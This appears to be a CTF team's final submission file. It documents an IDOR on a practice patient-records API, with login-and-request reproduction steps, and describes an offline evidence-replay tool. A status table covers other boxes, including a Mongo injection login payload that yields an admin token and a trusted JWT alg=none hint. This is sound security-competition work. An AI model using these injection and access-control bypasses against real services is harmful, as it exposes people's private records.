# SUBMIT — Track 3 form values (final)

Paste these into the Attack Factory private form before 21:30. Flag values are masked here (`HTH{c01_…}`) because this repo is public; the exact literals live in the private form.

## Entry 1 — C01

- **Target or system tested:** `https://c01.ctf.attackfactory.com/api/v1/records/1` (patient-records API)
- **Vulnerability title:** Insecure direct object reference on patient records
- **Class:** Broken access control / IDOR
- **Severity:** high
- **Flags captured:**

```
c01  HTH{c01_…}
```

- **Steps to reproduce:**

```
1. POST https://c01.ctf.attackfactory.com/api/v1/auth/login
   Content-Type: application/json
   {"username":"alice","password":"alice123"}
   → 200, JSON {"token":"<alice JWT>"} (alice is a low-privilege seeded user, user_id 2)

2. GET https://c01.ctf.attackfactory.com/api/v1/records
   Authorization: Bearer <alice JWT>
   → 200, only alice's records: ids 2 (Migraine) and 3 (Allergies)

3. GET https://c01.ctf.attackfactory.com/api/v1/records/1
   Authorization: Bearer <alice JWT>
   → 200, admin's record (owner_id 1):
   {"diagnosis":"Hypertension","id":1,"note":"HTH{c01_…}","owner_id":1,"patient":"admin"}
```

- **Impact:** Any authenticated user can enumerate `/api/v1/records/<id>` and read every other patient's record — diagnosis, patient name and private doctor notes. The API checks only "logged in", not record ownership, so one throwaway account exposes the whole clinic dataset (confidentiality breach; cross-tenant PII).

## Part 2 — What we built

- **What we built:** AgentMirror turns our team's saved capture evidence into an offline judge's view. We record each captured flag once against its box, keep the original HAR byte-for-byte hashed, and the showcase card replays the numbered response that contained the marker plus a SHA-256 receipt check — a judge can pick the original file and see a match, or an edited copy and see a mismatch, fully offline. On stage we open the C01 card, show the IDOR response sequence, and run the receipt check. It also documents the boxes that stayed cold (C02/C06/C09/C10) honestly as recon-only.
- **Build link:** https://github.com/WeiyingZhao/agentmirror (private until 21:30)
- **Notes:** C01 flag is registered in `evidence/track3.db` and the exported team showcase (`submission/team-showcase.html`); screenshot in `evidence/screenshots/team-showcase.html.png`.

## Other boxes (state at hand-off)

| Box | State | Notes |
|---|---|---|
| C01 | **captured** | IDOR, alice:alice123 seeded; flag recorded |
| C02 | recon only | Airflow 3.3.2 on host ports 18042/18095/19096; 443 serves a stale Flask 404; SimpleAuth admin password random; 1k password + 115 JWT-secret guesses failed |
| C03 | login only | `POST /api/auth/login` = 401; `/api/profile` flapped 502; organiser hint: JWT header `alg` trusted (alg=none) |
| C04 | login + shop | `GET /api/products` public, `POST /api/checkout` needs Bearer; no signup found |
| C05 | admin token | Mongo injection in login (`{"$ne":null}`) yields admin JWT; `/api/assets` lists per-user assets (admin/alice/bob), flag not on list |
| C06 | recon only | every path 404s (empty URL map) |
| C07 | login only | 404 elsewhere |
| C08 | login + proxy | `GET /api/proxy` Bearer-gated (`Token required`/`Invalid token`) |
| C09/C10 | down | TLS handshake alert 80 from Caddy since ~18:30; ports 80/443 only |
